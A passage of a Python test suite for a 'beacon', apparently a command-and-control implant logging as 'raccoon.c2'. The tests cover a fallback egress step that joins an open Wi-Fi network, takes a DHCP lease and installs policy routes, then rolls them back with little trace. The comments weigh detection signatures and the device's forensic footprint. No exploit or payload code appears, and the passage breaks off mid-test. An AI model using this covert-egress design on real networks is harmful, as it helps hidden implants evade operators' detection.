        self.assertNotIn("[error]", first._exec_egress("radio"))

        second = self.beacon(tap=self.open_ssid())
        self.onboard(second)
        self.radio(second, lease=self.a_lease(router="192.168.9.254"))
        self.assertNotIn("[error]", second._exec_egress("radio"))
        self.assertEqual(second._radio_displaced, theirs,
                         "the second process never learned what the first "
                         "one displaced: %r" % (second._radio_displaced,))

        second.stop()

        self.assertIn(theirs, self.kernel_table_routes,
                      "a repeat's clean stop abandoned the operator's "
                      "route: %r" % (self.kernel_table_routes,))
        self.assertIsNone(second._radio_ledger())

    def test_the_give_up_count_is_not_reset_by_a_later_install(self):
        # `displaced` is carried across a later install's write and
        # `tries` was not, so three starts that could not put a route
        # back got a fresh budget from the next successful rung-3
        # attempt -- an unbounded bound, on a device that keeps climbing
        # the rung, and with a stale route that is an indefinitely
        # repeated clobber.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        record = beacon._radio_ledger()
        record["tries"] = 2
        beacon._way_out_write("way_out_radio.route", record)

        # A second attempt of the rung, which rewrites the record.
        self.radio(beacon, lease=self.a_lease(router="192.168.9.254"))
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        kept = beacon._radio_ledger()
        self.assertEqual(kept["displaced"], theirs)
        self.assertEqual(kept["tries"], 2,
                         "the failed-replay count was reset by a later "
                         "install, so the bound is not a bound: %r"
                         % (kept,))

    def test_a_fresh_process_retires_a_record_with_nothing_to_say(self):
        # The retirement lives in the rollback's `if self._radio_route:`
        # arm, which is **never** true in a fresh process -- and a fresh
        # process is the whole point of a durable record. Measured over
        # three starts on a real kernel: the rung's own route in the
        # operator's table, the record on the disk, and the last two
        # starts saying nothing at all. "Nothing to put back, and this
        # rung's own route no longer in the table" is a record with no
        # reader left.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_ledger()["displaced"], "")

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted)
        restarted._way_out_sweep_radio()

        self.assertIsNone(
            restarted._radio_ledger(),
            "a fresh process left a record with nothing left to say")
        # And the start after that adds nothing, because there is
        # nothing to say. Counted rather than compared to an empty
        # list: the trail is append-only and shared, and the sweep
        # above legitimately wrote one line.
        before = len([entry for entry in self.trail(restarted)
                      if entry.get("event") == "sweep"])
        again = self.beacon(tap=self.open_ssid())
        self.onboard(again)
        self.radio(again)
        again._way_out_sweep_radio()
        after = len([entry for entry in self.trail(again)
                     if entry.get("event") == "sweep"])
        self.assertEqual(after, before,
                         "a start with nothing to sweep wrote a line")

    def test_the_audit_says_whose_a_leftover_route_is_when_it_knows(self):
        # The sentence read "this sweep records only what its own
        # install put there and took out, so it cannot tell" -- while
        # the replay had read `installed` moments earlier in the same
        # call. It can tell.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.kernel_addresses["10.88.0.1"] = 24     # keeps the route alive
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        mine = beacon._radio_ledger()["installed"]
        self.assertIn(mine, self.kernel_table_routes)

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted)
        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            restarted._way_out_sweep_radio()

        said = "\n".join(logs.output)
        self.assertIn("an earlier run of this process installed", said,
                      "the audit held the record that names the route and "
                      "said it could not tell: %r" % said)

    def test_a_mark_that_cannot_be_read_still_leaves_a_line(self):
        # This branch logged and returned, so there was no sweep line at
        # all -- which an operator reading the trail cannot tell from
        # "there was nothing to sweep", while a displacement may be on
        # record and an unknown route in the table. `ip` missing from a
        # unit's PATH is the failure this branch exists for.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        with mock.patch.object(beacon, "_radio_marked", lambda: None):
            with self.assertLogs("raccoon.c2", level="WARNING"):
                beacon._way_out_sweep_radio()

        swept = [entry for entry in self.trail(beacon)
                 if entry.get("event") == "sweep"]
        self.assertTrue(swept, "no line at all, which reads as nothing to "
                               "sweep")
        self.assertFalse(swept[-1]["rolled"])
        self.assertIn("could not be asked", swept[-1]["why"])

    def test_a_ledger_outlives_the_branch_that_deletes_the_marks(self):
        # The replay sat at the bottom of the last branch, so the branch
        # that deletes the marks and releases the client returned
        # *before* it -- and having deleted the marks, no later sweep
        # could reach the replay either, because the next start finds
        # nothing to sweep. Measured: an operator's table-100 default
        # gone for the life of the deployment, the ledger orphaned in
        # the state directory, and the trail saying the sweep rolled
        # everything back and left nothing in the table.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        # Killed; and something else took the address while it was dead,
        # so the rule is the only mark left.
        self.kernel_addresses.clear()
        self.kernel_table_routes[:] = []
        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route replace table 100 %s" % theirs, joined,
                      "the branch that deletes the marks did not put the "
                      "operator's route back: %r" % (joined,))
        self.assertIn(theirs, self.kernel_table_routes)
        self.assertFalse(
            os.path.exists(os.path.join(restarted._way_out_state_dir,
                                        "way_out_radio.route")),
            "the ledger was orphaned in the state directory")

    def test_a_ledger_whose_marks_are_gone_is_still_replayed(self):
        # And the branch before that one: no mark at all, which is what
        # the device looks like once something else has swept the rule
        # too. The route is still displaced, and the record is still the
        # only thing that knows it.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        del self.kernel_rules[:]
        self.kernel_addresses.clear()
        self.kernel_table_routes[:] = []
        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route replace table 100 %s" % theirs, joined,
                      "a ledger with no marks beside it was never used: %r"
                      % (joined,))
        self.assertIn(theirs, self.kernel_table_routes)

    def test_a_ledger_that_cannot_be_replayed_is_given_up_on(self):
        # It was retried at every single start: a `rolled: false` line
        # on the trail and a warning in the log, for the life of the
        # deployment, about a rung whose own rollback was clean. The
        # trail is what an operator reads to decide whether the box is
        # clean, so a line that cannot come true is worse than no line.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        ledger = os.path.join(beacon._way_out_state_dir,
                              "way_out_radio.route")
        self.assertTrue(os.path.exists(ledger))

        for start in (1, 2, 3):
            with self.subTest(start=start):
                restarted = self.beacon(tap=self.open_ssid())
                self.onboard(restarted)
                self.radio(restarted, fail_at="ip route replace")
                restarted._way_out_sweep_radio()
                swept = [entry for entry in self.trail(restarted)
                         if entry.get("event") == "sweep"][-1]
                self.assertFalse(swept["rolled"],
                                 "a sweep that could not put the route back "
                                 "said it finished")
                self.assertEqual(os.path.exists(ledger), start < 3,
                                 "the record was %s after %d failed starts"
                                 % ("kept" if start >= 3 else "dropped",
                                    start))

    def test_a_ledger_naming_a_device_that_is_gone_is_dropped_at_once(self):
        # The other way a record cannot come true, and the one that
        # needs no counter: an operator's route through an interface
        # that has since been removed.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        beacon._way_out_write("way_out_radio.route",
                              {"version": 2,
                               "installed": "default via 1.2.3.4 dev wlan0",
                               "displaced": "default via 10.0.0.1 dev gone0"})
        ledger = os.path.join(beacon._way_out_state_dir,
                              "way_out_radio.route")

        root = os.path.join(self.root, "sysfs-devices")
        os.makedirs(os.path.join(root, "wlan0"), exist_ok=True)
        ran = self.radio(beacon)
        # `_RADIO_SYSFS` and not `_SYSFS_NET`: this file reserves the
        # first for the per-device files and the second for the
        # interface list, and warns that a rig redirecting one leaves
        # the other reading the real kernel. The device check is a
        # per-device question.
        with mock.patch.object(beacon_mod, "_RADIO_SYSFS", root):
            with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                beacon._way_out_sweep_radio()

        self.assertIn("does not exist any more", "\n".join(logs.output))
        self.assertFalse(os.path.exists(ledger),
                         "a record naming a device that is gone was kept")
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "the sweep tried a replay it knew would fail: %r"
                         % (joined,))

    def test_half_a_record_is_not_a_record(self):
        # Without what this rung **installed**, a later process cannot
        # tell its own route from an operator's -- which is the whole
        # reason the file has two fields and the defect that made the
        # one-field version dangerous. A document missing it is refused
        # rather than half-read, and a version-1 file (one field, by
        # definition) is refused by the version check.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        for record in ({"version": 2,
                        "displaced": "default via 10.0.0.1 dev wlan0"},
                       {"version": 2, "installed": "",
                        "displaced": "default via 10.0.0.1 dev wlan0"},
                       {"version": 2, "installed": 17,
                        "displaced": "default via 10.0.0.1 dev wlan0"},
                       {"version": 2,
                        "installed": "default via 1.2.3.4 dev wlan0"},
                       {"version": 1,
                        "spec": "default via 10.0.0.1 dev wlan0"}):
            with self.subTest(record=record):
                beacon._way_out_write("way_out_radio.route", record)
                ran = self.radio(beacon)
                beacon._radio_replay_ledger(True)
                joined = [" ".join(argv) for argv in ran]
                self.assertEqual(
                    [c for c in joined if "route replace" in c], [],
                    "half a record was replayed: %r" % (record,))

    def test_a_record_that_is_not_a_route_is_dropped_not_run(self):
        # `_way_out_ours` proves who wrote the file, not that what is in
        # it is a route -- and this is the one durable input the sweep
        # acts on. The install writes `ip route show`'s own rendering of
        # a default, so `default` and a `dev <name>` are always there.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        for spec in ("", "   ", "10.0.0.0/8 via 10.0.0.1 dev wlan0",
                     "default via 10.0.0.1", "nonsense",
                     "default via 10.0.0.1 dev"):
            with self.subTest(spec=spec):
                beacon._way_out_write(
                    "way_out_radio.route",
                    {"version": 2,
                     "installed": "default via 1.2.3.4 dev wlan0",
                     "displaced": spec})
                ran = self.radio(beacon)
                beacon._radio_replay_ledger(True)
                joined = [" ".join(argv) for argv in ran]
                self.assertEqual(
                    [c for c in joined if "route replace" in c], [],
                    "a record that is not a route reached the kernel: %r"
                    % (joined,))

    def test_the_rollback_keeps_the_ledger_when_its_replay_failed(self):
        # The opposite of what this did: the one durable record of an
        # operator's displaced route was deleted by the attempt that
        # could not put it back, so nothing could try again. The sweep's
        # side had the rule right and this side did not -- the same
        # species one caller over.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon, fail_at="replace table 100 default via 10.77.0.1")
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        ledger = os.path.join(beacon._way_out_state_dir,
                              "way_out_radio.route")

        beacon.stop()

        self.assertTrue(os.path.exists(ledger),
                        "the record was deleted by the attempt that could "
                        "not put the route back, so nothing can try again")

    def test_the_rollback_takes_the_route_ledger_with_it(self):
        # The ordinary path: the process lives, puts the route back
        # itself, and must not leave a file for a later sweep to replay
        # a route that is already there -- or worse, one an operator has
        # changed since.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        ledger = os.path.join(beacon._way_out_state_dir,
                              "way_out_radio.route")
        self.assertTrue(os.path.exists(ledger),
                        "the install recorded nothing durable")

        beacon.stop()

        self.assertIn(theirs, self.kernel_table_routes)
        self.assertFalse(os.path.exists(ledger),
                         "the ledger file outlived the rollback that used it")

    def test_a_mark_the_kernel_cannot_be_asked_about_is_said_out_loud(self):
        # `None` is not "no residue", and this is the one place where
        # what cannot be read may be live: `ip` missing off a unit's
        # PATH was a silent return, no log line, no trail line, and the
        # residue left for the deployment.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        with mock.patch.object(beacon, "_radio_marked", lambda: None):
            with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                beacon._way_out_sweep_radio()
        self.assertIn("could not be asked", "\n".join(logs.output))

    def test_the_sweep_does_nothing_on_a_build_with_no_residue(self):
        # It runs at every start, so it must cost nothing when there is
        # nothing: one question to the kernel, and silence.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)

        beacon._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(
            [c for c in joined if not c.startswith("ip rule show")], [],
            "the sweep acted on a device with nothing of this rung's: %r"
            % (joined,))

    def test_starting_the_beacon_is_what_runs_the_sweep(self):
        # Asserted through `start()` and not only on the method, because
        # a sweep nothing calls is a sweep that never happens -- and the
        # case it exists for is a process that was killed, so there is
        # nobody left to call it by hand.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)

        with mock.patch.object(beacon_mod.threading, "Thread") as thread, \
                mock.patch.object(restarted, "_init_proxy", lambda: None):
            restarted.start()
        self.assertTrue(thread.called, "the loop was never started")

        joined = [" ".join(argv) for argv in ran]
        self.assertTrue(
            [c for c in joined if c.startswith("ip addr del")],
            "`start()` did not sweep the rung an earlier run left up: %r"
            % (joined,))
        self.assertEqual(self.kernel_rules, [])

    def test_the_ledger_survives_a_repeat_of_the_rung(self):
        # A repeat is the ordinary case -- no verb tests its own result.
        # The second attempt finds only this rung's own route, reads
        # back nothing, correctly -- and that nothing overwrote the
        # operator's route from the first attempt, so every later
        # rollback restored nothing and said every step had been undone.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.0.0.1 dev eth9"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, theirs)

        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, theirs,
                         "the repeat forgot the operator's route")
        del ran[:]

        beacon.stop()

        self.assertIn(theirs, self.kernel_table_routes,
                      "the operator's route was not put back after a "
                      "repeat: %r" % (self.kernel_table_routes,))
        self.assertEqual(
            [spec for spec in self.kernel_table_routes
             if spec == "default via 192.168.9.1 dev wlan0"], [],
            "the rung's own route was left behind: %r"
            % (self.kernel_table_routes,))

    def test_an_operators_identical_route_is_not_deleted_by_name(self):
        # The other side of the same reading: an operator who holds
        # exactly the route this rung installs -- `default via <the
        # guest gateway> dev wlan0` in table 100 -- had it deleted by
        # name on the way out, by a rollback whose sentence says it undid
        # only its own steps. `_radio_route` is what tells "the previous
        # attempt's" from "theirs".
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 192.168.9.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        # And their own address in that subnet, because a route via a
        # gateway is only valid while something on the device can reach
        # it: the kernel deletes the route when the last address that
        # could is removed -- measured -- so an operator holding this
        # route holds an address like this one, and without it the test
        # would be asserting about a state the kernel does not keep.
        self.kernel_addresses["192.168.9.7"] = 24
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route del" in c], [],
                         "a route this rung found already there was deleted "
                         "by name: %r" % (joined,))
        self.assertEqual(self.kernel_table_routes, [theirs])

    def test_an_earlier_runs_record_outlives_a_route_this_one_disowns(self):
        # `installed` is "what this rung has put in that table, **ever**"
        # -- this attempt's route when it is this rung's, and otherwise
        # whatever an earlier attempt recorded. The second half is
        # reachable and was pinned by nothing: the mutation that drops
        # it (`mine = self._radio_route or ""`) passed the whole module.
        #
        # Four processes, measured:
        #
        #   p1 on one guest network, table 100 empty: installs
        #      `default via 192.168.9.1 dev wlan0` and records it.
        #      Killed, no teardown.
        #   an operator then uses table 100 for their own policy
        #      routing over the same radio, replacing what is in that
        #      key with `default via 10.50.0.1 dev wlan0`.
        #   p2, whose lease on that network names the same gateway,
        #      finds exactly the route it would install already there
        #      and rightly disowns it -- no `del`, nothing claimed.
        #   p3's sweep is the thing that reports residue.
        #
        # With the fallback p2 keeps p1's record and p3's sweep writes
        # `route_left: default via 10.50.0.1 dev wlan0`. Without it, p2
        # **deletes** the record and p3's sweep writes nothing at all:
        # the one durable memory that this rung has ever been in table
        # 100 is gone, so every later start walks past the operator's
        # policy table in silence -- which is the same species as "the
        # audit runs even where the replay does not", one reader over.
        one = self.beacon(tap=self.open_ssid())
        self.onboard(one)
        self.radio(one)
        self.assertNotIn("[error]", one._exec_egress("radio"))
        p1_route = one._radio_ledger()["installed"]

        theirs = "default via 10.50.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.50.0.9"] = 24
        two = self.beacon(tap=self.open_ssid())
        self.onboard(two)
        ran = self.radio(two, lease=self.a_lease(address="10.50.0.42",
                                                 router="10.50.0.1"))
        self.assertNotIn("[error]", two._exec_egress("radio"))

        self.assertEqual(two._radio_route, "",
                         "this test needs p2 to have disowned the route it "
                         "found")
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route del" in c], [],
                         "p2 deleted a route it had just decided was "
                         "somebody else's: %r" % (joined,))
        record = two._radio_ledger()
        self.assertIsNotNone(
            record,
            "p2 threw away the record of what an earlier run of this rung "
            "put in the operator's policy table")
        self.assertEqual(record["installed"], p1_route)
        self.assertEqual(record["displaced"], "",
                         "a displacement that never happened is on record")

        three = self.beacon(tap=self.open_ssid())
        self.onboard(three)
        self.radio(three)
        three._way_out_sweep_radio()

        swept = [entry for entry in self.trail(three)
                 if entry.get("event") == "sweep"]
        self.assertTrue(swept,
                        "the sweep said nothing about a table this rung has "
                        "been in, because the record naming it was gone")
        self.assertEqual(swept[-1]["route_left"], theirs,
                         "the sweep does not say what is in that table: %r"
                         % (swept[-1],))

    def test_an_operators_identical_route_is_not_called_this_rungs(self):
        # The half of that reading the record got wrong. The install
        # decides the route is not its own -- rightly, and issues no
        # `del` -- and then recorded `installed: <that route>` anyway,
        # twenty lines before the decision was made. Both readers of
        # `installed` take it as proof of ownership, so:
        #
        #   * the teardown answered "table 100 still holds `<the
        #     operator's route>`, the route this rung installed, so it
        #     is **not** clean", with `rolled` false;
        #   * rung 4 reads that `rolled` to write "an address, an
        #     association and a DHCP client may be left on the radio" at
        #     the moment of the one irreversible move -- with no rule,
        #     no address and no client on the device;
        #   * and the startup sweep repeated the accusation at **every
        #     start for ever**, because its retirement needs `route !=
        #     installed` and that could never become true.
        #
        # Measured on a real kernel across four processes.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 192.168.9.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["192.168.9.7"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_route, "",
                         "this test needs the install to have disowned the "
                         "route it found")
        self.assertIsNone(beacon._radio_ledger(),
                          "the record claims a route this rung decided was "
                          "somebody else's")
        # **And the file is not there at all**, rather than there and
        # reading as nothing: this page counts the files this feature
        # puts on a device whose forensic footprint is the one number
        # it says has to be right, and a record with neither half is
        # not a record.
        self.assertFalse(
            os.path.exists(os.path.join(beacon._way_out_state_dir,
                                        "way_out_radio.route")),
            "a record with nothing to say was left on the disk")

        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a step of this rung failed")

        self.assertTrue(rolled,
                        "the teardown called an operator's own route its "
                        "own residue: %r" % answer)
        self.assertNotIn("not** clean", answer)
        self.assertIn(theirs, self.kernel_table_routes)

        # And three later starts say nothing, rather than repeating it.
        for start in (1, 2, 3):
            with self.subTest(start=start):
                again = self.beacon(tap=self.open_ssid())
                self.onboard(again)
                self.radio(again)
                before = len([entry for entry in self.trail(again)
                              if entry.get("event") == "sweep"])
                again._way_out_sweep_radio()
                after = [entry for entry in self.trail(again)
                         if entry.get("event") == "sweep"]
                self.assertEqual(len(after), before,
                                 "a start wrote a sweep line about an "
                                 "operator's own route: %r" % (after[-1:],))

    def test_a_repeat_does_not_record_its_own_route_as_displaced(self):
        # A repeat is the ordinary case -- no verb tests its own result
        # -- and the ledger is taken per attempt. Recording the rung's
        # own route made the rollback either put it back after saying it
        # was gone, or warn that a route it had deleted itself was
        # "displaced" and lost.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, "",
                         "the rung recorded its own route as an operator's")
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(
            [c for c in joined if c.startswith("ip route replace")], [],
            "the rollback put the rung's own route back: %r" % (joined,))
        self.assertEqual(self.kernel_table_routes, [])

    def test_a_failure_before_the_install_deletes_no_route(self):
        # The `del` was `default dev <iface> table 100` and
        # unconditional, so every failure before the install -- an
        # association refused, which is the ordinary guest-network
        # failure -- deleted an operator's default on the radio that
        # this rung had never put there, at a metric it never uses, with
        # nothing recorded anywhere.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 192.168.77.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        ran = self.radio(beacon, fail_at="iw dev wlan0 connect")

        self.assertIn("[error]", beacon._exec_egress("radio"))

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route del" in c], [],
                         "a route this rung never installed was deleted: %r"
                         % (joined,))
        self.assertEqual(self.kernel_table_routes, [theirs])

    def test_the_prefix_the_kernel_reports_beats_the_leases_guess(self):
        # `_radio_lease` answers /24 for a lease with no `option
        # subnet-mask`, and the state the lease's address is a candidate
        # *for* is the one where the rule reader cannot supply a prefix
        # -- so the guess was what got used, and `ip addr del <x>/24`
        # against a /22 is refused by the kernel: the address stays on
        # the radio with its lease already released. Twenty lines below,
        # this method refuses to guess at all.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon, lease=(
            "lease {\n  fixed-address 192.168.9.42;\n"
            "  option subnet-mask 255.255.252.0;\n"
            "  option routers 192.168.9.1;\n}\n"))
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(self.kernel_addresses, {"192.168.9.42": 22})
        # The kernel as a first rollback left it: the rule gone, the
        # address still there -- and a lease file that no longer says
        # what length it is, which is the /24 fallback `_radio_lease`
        # answers with.
        self.kernel_rules[:] = []
        with open(os.path.join(beacon._way_out_state_dir,
                               "way_out_radio.lease"), "w") as handle:
            handle.write("lease {\n  fixed-address 192.168.9.42;\n"
                         "  option routers 192.168.9.1;\n}\n")
        self.assertEqual(
            beacon_mod._radio_lease(
                os.path.join(beacon._way_out_state_dir,
                             "way_out_radio.lease"))[1], 24,
            "this test is not reproducing the case it is about")
        ran = self.radio(beacon)
        beacon._radio_rollback_report("wlan0", None, "a later outage")

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip addr del 192.168.9.42/22 dev wlan0", joined,
                      "the address was deleted at the lease's guess rather "
                      "than at the length the kernel reports: %r" % (joined,))
        self.assertEqual(self.kernel_addresses, {})

    def test_a_repeat_of_a_working_rung_still_knows_it_raised_the_radio(self):
        # A repeat is the ordinary case -- no verb tests its own result
        # -- and the "did this rung raise the interface" reading was
        # made from scratch on each attempt. The second attempt found
        # the radio up, because its own first attempt had raised it, so
        # the teardown left it up and said "as this rung found it" with
        # `rolled` true. Measured on a real kernel with every command
        # succeeding. A radio left up is the detection signature on the
        # 13 W budget this rung refuses a USB adapter over.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.sysfs(state="down")
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertTrue(beacon._radio_raised)
        # The kernel as the first attempt left it.
        self.sysfs(state="up")
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertTrue(beacon._radio_raised,
                        "the repeat forgot that this process raised the "
                        "radio, so nothing will ever put it back down")
        del ran[:]

        answer = beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip link set wlan0 down", joined,
                      "the radio this rung raised was left up: %r"
                      % (joined,))
        self.assertIsNone(answer)

    def test_a_rule_that_is_not_this_rungs_is_not_this_rungs_to_remove(self):
        # The safety property of asking the kernel, in all three
        # directions it can be got wrong -- and the first form of this
        # test only swept the first of them.
        #
        #   * another table, which is not this rung's;
        #   * **this rung's table at another priority**, which is an
        #     operator's own `ip rule add from <their address> table
        #     100` -- nothing reserves 100, it is the number every Linux
        #     policy-routing document uses for its example, and a reader
        #     that asked "which addresses have a rule into table 100"
        #     deleted their management address on the radio under a
        #     sentence saying it undid only its own steps. That is the
        #     `addr flush` this rung refuses, by another route;
        #   * a **negated** rule at this rung's own table and priority,
        #     where `index("from") + 1` is an address this rung never
        #     installed.
        for seeded in (("10.9.9.9", "200", "29999"),
                       ("10.9.9.9", "100", "29998"),
                       ("10.9.9.9", "100", "1000")):
            with self.subTest(rule=seeded):
                # The kernel's tables back to empty, and not `setUp()`
                # again: a second `setUp` leaves this case holding two
                # scratch directories and two sets of cleanups.
                self.kernel_rules[:] = []
                self.kernel_addresses.clear()
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                self.kernel_rules.append(seeded)
                self.kernel_addresses["10.9.9.9"] = 24
                ran = self.radio(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("radio"))
                del ran[:]

                beacon.stop()

                joined = [" ".join(argv) for argv in ran]
                self.assertIn("ip addr del 192.168.9.42/24 dev wlan0", joined)
                self.assertEqual(
                    [c for c in joined if "10.9.9.9" in c], [],
                    "the rollback took an address this rung never "
                    "installed: %r" % (joined,))

    def test_a_negated_rule_at_this_rungs_priority_is_not_read(self):
        # `ip rule add not from 10.1.2.3 table 100 pref 29999` prints
        # `29999: not from 10.1.2.3 lookup 100` -- measured -- and
        # `parts.index("from") + 1` is the address either way. Nothing
        # here adds a negated rule, so one at this priority is somebody
        # else's and its address is not this rung's to delete.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.kernel_rules.append(("not 10.1.2.3", "100", "29999"))
        self.kernel_addresses["10.1.2.3"] = 24
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip addr del 192.168.9.42/24 dev wlan0", joined,
                      "the rung's own address was not removed: %r"
                      % (joined,))
        self.assertEqual([c for c in joined if "10.1.2.3" in c], [],
                         "a negated rule's address was read as this rung's: "
                         "%r" % (joined,))

    def test_a_named_table_does_not_hide_this_rungs_own_rules(self):
        # iproute2 resolves the table number through
        # `/etc/iproute2/rt_tables` and `rt_tables.d`, so on a host where
        # anything has named table 100 every rule prints `lookup guest`
        # -- measured. A reader that compared that word against `100`
        # answered "none of these are mine", and the rollback left the
        # address configured with its lease already released, under a
        # sentence saying every step had been undone. The kernel does the
        # matching now.
        self.kernel_table_names["100"] = "guest"
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip addr del 192.168.9.42/24 dev wlan0", joined,
                      "the rung's own address was left on the radio because "
                      "this host names its routing table: %r" % (joined,))

    def test_an_address_the_kernel_reports_no_prefix_for_keeps_its_length(
            self):
        # `no prefix is ever guessed` is this reader's own claim, and the
        # first form of it ended in `prefixes.get(address, 24)`. An
        # address with a rule and nothing on the interface -- the address
        # read failed, or the address is already gone -- was then deleted
        # at /24, which is the wrong-prefix delete the rollback reads the
        # lease to avoid: `ip addr del <x>/24` against a /22 answers
        # "Address not found" and leaves it configured.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # A rule from an attempt whose address is not on the interface.
        self.kernel_rules.append(("192.168.9.77", "100", "29999"))
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip rule del from 192.168.9.77 table 100 pref 29999",
                      joined, "the rule was left behind: %r" % (joined,))
        self.assertEqual(
            [c for c in joined if "addr del 192.168.9.77" in c], [],
            "an address was deleted at a prefix nobody reported: %r"
            % (joined,))


    def test_a_rollback_without_the_lease_still_removes_what_it_was_given(
            self):
        # The lease file carries the prefix, and it is a file: an
        # operator can delete it, and the page tells them to delete its
        # neighbour. So the address the caller passes is removed whether
        # or not the file still names it -- `Beacon.stop()` passes
        # `_way_out_source`, which outlives the file -- at the /24 the
        # reader falls back to when there is nothing to read.
        #
